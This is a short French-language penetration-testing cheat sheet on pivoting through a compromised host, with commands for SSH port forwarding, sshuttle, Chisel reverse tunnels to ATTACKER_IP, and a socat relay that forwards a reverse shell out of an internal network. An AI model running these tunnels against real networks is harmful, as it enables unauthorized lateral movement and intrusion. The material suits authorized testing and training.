# Pivoting & Port Forwarding

## 1. SSH Tunneling
```bash
# Local Port Forwarding : accéder à 10.10.10.5:8080 (interne) via localhost:8080
ssh -N -L 8080:10.10.10.5:8080 user@PIVOT_IP

# Dynamic SOCKS5 Proxy (avec proxychains) : écouter sur localhost:1080
ssh -N -D 1080 user@PIVOT_IP
# Utiliser avec : proxychains4 nmap -sT -Pn 10.10.10.5

# Remote Port Forwarding : exposer un port local (8000) sur le pivot (9000)
ssh -N -R 9000:127.0.0.1:8000 user@PIVOT_IP
```

## 2. sshuttle (VPN over SSH — le plus simple sous Linux)
```bash
sshuttle -r user@PIVOT_IP 10.10.10.0/24
# Avec clé SSH :
sshuttle -r user@PIVOT_IP 10.10.10.0/24 --ssh-cmd 'ssh -i id_rsa'
```

## 3. Chisel (HTTP tunnel — sans SSH)
```bash
# Attaquant (serveur SOCKS5 sur 1080) :
./chisel server -p 8080 --reverse

# Cible / Pivot (client) :
./chisel client ATTACKER_IP:8080 R:socks
# Ou redirection d'un port précis :
./chisel client ATTACKER_IP:8080 R:8888:127.0.0.1:8888
```

## 4. Socat (Relais TCP rapide)
```bash
# Sur le pivot : redirige port 4444 vers l'attaquant (utile pour reverse shell depuis réseau interne)
socat TCP-LISTEN:4444,fork TCP:ATTACKER_IP:4444
```
